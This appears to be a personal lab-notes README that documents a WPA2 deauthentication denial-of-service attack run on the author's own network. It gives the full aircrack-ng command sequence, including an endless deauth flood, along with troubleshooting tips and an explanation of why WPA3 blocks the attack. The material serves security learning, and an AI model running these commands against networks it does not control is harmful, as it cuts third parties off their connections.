# WiFi DoS Attack — Lab Notes

Personal documentation of a WPA2 deauthentication attack tested on my own network for educational purposes. This repo covers how the attack works, the tools used, errors encountered, and key takeaways about WiFi security.

> **Disclaimer:** Everything documented here was performed on my own network with full ownership. Performing this attack on any network you do not own is illegal under India's IT Act and similar laws worldwide. This repo is strictly for education.

---

## Overview

| Detail | Info |
| --- | --- |
| Date | May 22, 2026 |
| OS | Kali Linux |
| Tools | aircrack-ng suite |
| Hardware | TP-Link WiFi Adapter (₹650) |
| Target | My own home network (WPA2) |
| Attack Type | Deauthentication Flood (DoS) |

---

## How the Attack Works

WPA2 uses management frames to handle connections between a router and its clients. One of these is the **deauthentication frame** — it tells a device to disconnect from the network.

The core flaw: **these frames have no authentication or signature**. Any device that knows the router's BSSID (which is publicly broadcast every 100ms in beacon frames) can forge a deauth packet and send it to any client. The client receives it, trusts it blindly, and disconnects.

Sending these in a continuous loop keeps all devices on the network disconnected for as long as the attack runs.

---

## Requirements

- A computer running Kali Linux
- A WiFi adapter that supports monitor mode and packet injection
  - Used: TP-Link adapter (~₹650)
  - Check compatibility at [aircrack-ng compatible adapters list](https://www.aircrack-ng.org/doku.php?id=compatible_cards)
- aircrack-ng suite (pre-installed on Kali)

---

## Steps

> Replace placeholders before running:
> - `<BSSID>` — your router's MAC address, e.g. `4E:93:0B:2C:26:B1`
> - `<CHANNEL>` — your network's channel number, e.g. `4`
> - `<INTERFACE>` — your WiFi adapter name, e.g. `wlan0`

**Step 1 — Kill interfering processes**

```bash
sudo airmon-ng check kill
```

**Step 2 — Enable monitor mode**

```bash
sudo airmon-ng start <INTERFACE>
```

**Step 3 — Scan nearby networks**

Note the BSSID and channel of your target network from the output.

```bash
sudo airodump-ng <INTERFACE>
```

**Step 4 — Lock onto your network (Terminal 1)**

```bash
sudo airodump-ng -c <CHANNEL> --bssid <BSSID> <INTERFACE>

# Example:
# sudo airodump-ng -c 4 --bssid XX:XX:XX:XX:XX:XX wlan0
```

**Step 5 — Start the deauth flood (Terminal 2)**

`--deauth 0` sends infinite packets. Press `Ctrl+C` to stop.

```bash
sudo aireplay-ng --deauth 0 -a <BSSID> <INTERFACE>

# Example:
# sudo aireplay-ng --deauth 0 -a XX:XX:XX:XX:XX:XX wlan0
```

**Step 6 — Stop and restore**

Press `Ctrl+C` in both terminals, then run:

```bash
sudo airmon-ng stop <INTERFACE>
sudo systemctl restart NetworkManager
```

---

## Errors and Fixes

| Error | Cause | Fix |
| --- | --- | --- |
| `No such BSSID available` | Adapter jumping channels, not locked | Run Step 4 in Terminal 1 first before Step 5 |
| `AP uses channel 1, adapter on channel 4` | Wrong BSSID copied from scan output | Re-check and copy the correct BSSID |
| `wlan0mon: No such device` | Adapter does not create a virtual monitor interface | Use `wlan0` directly instead of `wlan0mon` |
| `0 packets captured` | Wrong driver loaded for the adapter | Reinstall the correct driver for your adapter model |

---

## Why This Does Not Work on WPA3

WPA3 mandates **Management Frame Protection (802.11w)** — all management frames including deauth are cryptographically signed using session keys. A forged frame from an attacker carries an invalid or missing signature, and the client ignores it entirely.

This completely breaks the deauth attack workflow.

| Attack | WPA2 | WPA3 |
| --- | --- | --- |
| Deauth flood | Vulnerable | Blocked by MFP |
| Offline password cracking | Vulnerable | Blocked by SAE |
| Downgrade attack | Not applicable | Works if WPA2 fallback is enabled |

---

## Key Takeaways

- A ₹650 adapter is enough to bring down a WPA2 network
- The attack exploits a 20-year-old design gap in the 802.11 standard, not a bug
- WPA3 fixes this at the protocol level, but most home routers still run WPA2
- Strong, random passwords still matter even after patching the deauth issue
- Security is about raising the cost of an attack, not making it impossible

---

## References

- [Aircrack-ng Documentation](https://www.aircrack-ng.org/documentation.html)
- [Dragonblood — WPA3 Vulnerabilities (Mathy Vanhoef)](https://wpa3.mathyvanhoef.com/)
- [IEEE 802.11w — Management Frame Protection](https://en.wikipedia.org/wiki/IEEE_802.11w-2009)
- [Compatible WiFi Adapters for Packet Injection](https://www.aircrack-ng.org/doku.php?id=compatible_cards)
